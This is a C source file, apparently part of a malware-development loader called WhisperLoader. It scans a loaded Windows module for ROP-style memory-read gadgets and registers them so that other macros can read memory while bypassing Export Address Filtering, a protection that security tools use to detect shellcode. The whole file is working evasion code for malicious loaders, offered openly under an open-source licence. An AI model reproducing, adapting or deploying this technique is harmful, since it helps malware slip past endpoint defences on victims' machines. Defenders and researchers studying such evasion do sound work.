// Copyright 2026 MalDev Academy
// WhisperLoader - Licensed under the Apache License, Version 2.0 (the "License")
// https://github.com/Maldev-Academy/WhisperLoader

#include "DbgMacros.h"
#include "ReadThroughGadgets.h"

//
// Scans a module's executable section for ROP-style read gadgets and installs them
// for use by the EAF-bypass read macros (ReadQwordViaGadget, etc.).
//
// Locates three gadget shapes: 8/4/2-byte reads & accepting either [rax] or [rcx]
// as the source operand. 
//
// The QWORD gadget is mandatory; DWORD and WORD gadgets are optional (the caller
// can fall back to QWORD reads with masking if needed).
//
BOOL InitializeUnguardGadget(IN HMODULE hModule)
{
#define READ_GADGET_STUB_QWORD      0xC3008B48      // 48 8B 00 C3  |    mov rax, [rax]; ret
#define READ_GADGET_STUB_DWORD      0xC3008B        // 8B 00 C3     |    mov eax, [rax]; ret
#define READ_GADGET_STUB_WORD       0xC300B70F      // 0F B7 00 C3  |    movzx eax, word [rax]; ret

#define READ_GADGET_STUB_QWORD_ALT  0xC3018B48      // 48 8B 01 C3  |    mov rax, [rcx]; ret
#define READ_GADGET_STUB_DWORD_ALT  0xC3018B        // 8B 01 C3     |    mov eax, [rcx]; ret
#define READ_GADGET_STUB_WORD_ALT   0xC301B70F      // 0F B7 01 C3  |    movzx eax, word [rcx]; ret

    PIMAGE_DOS_HEADER       pDosHeader      = (PIMAGE_DOS_HEADER)hModule;
    PIMAGE_NT_HEADERS       pNtHeaders      = NULL;
    PIMAGE_SECTION_HEADER   pSection        = NULL;
    ULONG_PTR               uTextStart      = 0,
                            uQwordGadget    = 0,
                            uDwordGadget    = 0,
                            uWordGadget     = 0;
    SIZE_T                  cbText          = 0,
                            i               = 0;

    if (!hModule) return FALSE;

    // Scan range: the first executable section (SizeOfRawData); no executable section -> the whole image
    pNtHeaders = (PIMAGE_NT_HEADERS)((PBYTE)hModule + pDosHeader->e_lfanew);
    if (pDosHeader->e_magic != IMAGE_DOS_SIGNATURE || pNtHeaders->Signature != IMAGE_NT_SIGNATURE)
        return FALSE;

    uTextStart = (ULONG_PTR)hModule;
    cbText     = pNtHeaders->OptionalHeader.SizeOfImage;
    pSection   = IMAGE_FIRST_SECTION(pNtHeaders);

    for (WORD wIdx = 0; wIdx < pNtHeaders->FileHeader.NumberOfSections; wIdx++, pSection++)
    {
        if (pSection->Characteristics & IMAGE_SCN_MEM_EXECUTE)
        {
            uTextStart = (ULONG_PTR)hModule + pSection->VirtualAddress;
            cbText     = pSection->SizeOfRawData ? pSection->SizeOfRawData : pSection->Misc.VirtualSize;
            break;
        }
    }

    // Byte-by-byte signature search across the scan window (the last 3 bytes cannot hold a DWORD gadget)
    for (i = 0; i + sizeof(DWORD) <= cbText; i++)
    {
        DWORD dwStub = *(DWORD*)(uTextStart + i);

        // QWORD gadget: full 4-byte match since the stub is exactly 4 bytes
        if (!uQwordGadget && (dwStub == READ_GADGET_STUB_QWORD || dwStub == READ_GADGET_STUB_QWORD_ALT))
            uQwordGadget = uTextStart + i;

        // DWORD gadget: stub is only 3 bytes, so mask off the high byte before comparing
        else if (!uDwordGadget && ((dwStub & 0x00FFFFFF) == READ_GADGET_STUB_DWORD || (dwStub & 0x00FFFFFF) == READ_GADGET_STUB_DWORD_ALT))
            uDwordGadget = uTextStart + i;

        // WORD gadget: full 4-byte match (movzx + ret = 4 bytes)
        else if (!uWordGadget && (dwStub == READ_GADGET_STUB_WORD || dwStub == READ_GADGET_STUB_WORD_ALT))
            uWordGadget = uTextStart + i;

        // Early exit once all three gadget sizes have been located
        if (uQwordGadget && uDwordGadget && uWordGadget)
            break;
    }

#undef READ_GADGET_STUB_QWORD
#undef READ_GADGET_STUB_DWORD
#undef READ_GADGET_STUB_WORD
#undef READ_GADGET_STUB_QWORD_ALT
#undef READ_GADGET_STUB_DWORD_ALT
#undef READ_GADGET_STUB_WORD_ALT

    // QWORD gadget is mandatory; without it, the read primitive can't function at all
    if (!uQwordGadget) return FALSE;

    // Publish the resolved gadget addresses to global state for the READ_* macros to use
    SetGadget(uQwordGadget, uDwordGadget, uWordGadget);

    return TRUE;
}
